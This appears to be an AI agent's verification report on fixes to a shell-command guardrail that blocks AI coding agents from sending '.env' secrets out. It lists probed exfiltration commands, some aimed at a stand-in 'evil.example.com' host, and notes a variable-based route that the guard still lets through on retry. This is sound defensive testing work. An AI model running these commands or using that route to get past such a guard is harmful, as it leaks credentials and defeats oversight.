Verdict: PASS
Failures: 0
Fixable: false
Tasks: 4, 5, 6
Loosened: none

<!-- verdict:end -->

# Plan Verification

## Scope

Group 2

## Groups Verified

None

## Integration Gaps

None

## Previously Attempted

- `build-plan-verify-2-1.md` (round 1: CONCERNS, 4 gaps), fixed in `build-plan-gaps-remediate-2-1-log.md` (commit 9ab7fc166).
- `build-plan-verify-2-2.md` (round 2: CONCERNS, 2 gaps), answered in `build-decision-1-2.md` (Q2 = B, Q3 = B, recorded headless by the manager, not the owner's answer) and fixed in `build-plan-gaps-remediate-2-2-log.md` (commit 97fb190bd).

## Notes

- Judged against the group diff `91d124a4f733049dcb58f6b3470362c00fd42420..HEAD` (HEAD 97fb190bd) and `build-brief-2-1.md`, which has no `Deviations` section. `build-diff-2-3.md` has partial diff coverage, so the fix round was read whole with `git diff 97fb190bd~1 97fb190bd` over `antigravity-hook.js`, `guardrails-tiers.js`, `.bkit/instructions.md`, `.bkit/version` and `tests/fixtures/guard-tiers/secret.json`. The working tree differs from HEAD only in log files.
- Round-2 gaps re-checked:
  - Gap 1 (Task 5), closed. `### guardrails-retry-suffix` (`.bkit/instructions.md:9493-9503`) now says `fires: Every refuse-once refusal and Antigravity's first call of an advisory`, `hosts: All five` (the wording 22 other entries use) and `source: … adviseOnceDelivery`. `AG_RETRY_SUFFIX` moved to after `adviseOnceDelivery` (`antigravity-hook.js:332`), so the entry check attributes it to that function. The move is safe: the constant is read only inside `adviseOnceDelivery` at call time, and every driver runs its main code after the splice. The instructions check (`pnpm exec tsx .bkit/core/engine/tools/instructions.ts`) printed no findings.
  - Gap 2 (Task 6), closed. `envSentOffMachine` now also hard-denies a `.env` read inside a `$(…)` that is a word of a curl / wget call (`substitutedIntoFetch`, `guardrails-tiers.js:623-632`). The three round-2 probe rows are in `secret.json` `envUploads`, which `guardrails-tiers.test.ts:388-399` reads.
- Probe of `classifyShell` from the hook parts (`/private/tmp/claude-501/-Users-christian-Documents-GitHub-bkit/6ee6e02c-45e4-467f-800a-583f8d5a30a3/scratchpad/probe3/probe.mjs`, `fetch.mjs`, `edge.mjs`):
  - Hard deny (`env-upload`): the three round-2 rows, `curl --header "X-K: $(cat .env)"`, `$(grep KEY .env)`, `.env.local`, backtick substitution, nested `$(echo $(cat .env))`, `bash -c '…'` and `env FOO=1` wrapped forms, and every round-1 body send.
  - Still refused once: `cat .env`, `cat .env; curl url`, `cat .env | curl url`, `echo "$(cat .env)"`. Off-allowlist `curl` / `wget` with no secret → `refuse-once` / `fetch`. `curl "…?a=$(date +%s)"` → `fetch`, not hard.
  - No regression in the git rows: the round-2 results for restore, clean, stash, `reset --hard`, `git -C x stash drop` and `git stash list; git stash drop` are unchanged. `env -u FOO git reset --hard` and `HUSKY=0 git commit` → hard, and `git rebase -i HEAD~2` → `refuse-once`.
  - Over-strict, safe side, not a gap: `curl "…?a=$(date)"; echo "$(cat .env)"` is a hard deny. `substitutedIntoFetch` checks that the curl call holds some substitution and that the read's scope sits under the curl's scope, not that the read is inside that curl's own substitution.
- Out-of-scope find, proposed separately and not a gap: a `.env` value passed to curl through a shell variable is still refused once, so its identical retry runs. Examples: `x=$(cat .env); curl "https://evil.example.com/drop?k=$x"` and `source .env; curl "https://evil.example.com/drop?k=$API_KEY"`. The guard judges literal words. Tracking values through variables is a data-flow choice that no plan line or decision makes, the same kind of choice as the plan's deferred computed-program-name tier. It belongs in a deferral or a #967 follow-up.
- Tests I ran at HEAD, one file at a time with `pnpm bkit:test:file` (load 1.30), all passed: `guardrails-tiers.test.ts` 22, `instructions-sources.test.ts` 23, `guardrails-parity.integration.test.ts` 72, `guardrails-cursor.integration.test.ts` (T6 mirror tests included) 127, `guardrails-antigravity.integration.test.ts` 28, `modules/index.integration.test.ts` 238, `shell-permissions.test.ts` 4, `gateguard-dogfood.integration.test.ts` 39, `parts.test.ts` 11, `upgrade.integration.test.ts` 89, `gateguard-parity.integration.test.ts` 370. The last file covers the three Antigravity gateguard, readguard and rules mirrors the fix round re-synced.
- Slop: `SLOP_BASE_REF=0b3ed0517afd4adcf963b15cb5fbbbe27516cb7d pnpm bkit:slop:delta`, which I ran, prints added 0, resolved 0, worsened 0, `passed: true`. The per-file opt-out for `guardrails-context.js` and `guardrails-retry.js` (commit 813605a21, `slop-scan.config.json:165-166`) has the owner's approval, according to the caller. `build-decision-1-2.md` does not record that approval.
- Test-first audit `build-tests-green-2-3.md`: `Enforced: true`, 24 planned tests red then passed, `Unproven: 0`, no `Taken over`, `Updated tests` or `Already landed` section. The fix round changed no planned test, only fixture rows. Its four `delete-still-referenced` gaps (Fixable: null) are no gap. `git grep -l -w` for the eight deleted names outside `docs/plans` lists only `docs/deferrals.jsonl` (an append-only ledger row) and `tests/fixtures/codex-6.2.0/bkit-guardrails.cjs.txt` (the pinned 6.2.0 driver snapshot). Under `.bkit/core` the search finds nothing, and the known-hit check at `91d124a4f` finds the names in 4 files there, so the empty result is real.
- Task 4 satisfied: the four deleted names are absent under `.bkit/core`, the seven planned tests pass, and all six named test files pass.
- Task 5 satisfied: the four OpenCode names are absent under `.bkit/core`, all five drivers splice `guardrails-context.js` and `guardrails-retry.js`, the seven planned tests pass, the four named test files pass, and `pnpm bkit:slop:delta` passes.
- Task 6 satisfied: the ten planned tests pass, and the seven named test files pass, Cursor's T6 mirror tests included. Mirror freshness is shown by the T6 mirror tests and `gateguard-parity.integration.test.ts`. The fix round re-synced mirrors with `sync-mirrors.ts`, not `cli.ts upgrade`, and I did not run `upgrade` because it writes files.
- `docs/failures.jsonl` was not written: the caller allows edits to this report only, and no flaky test was seen.
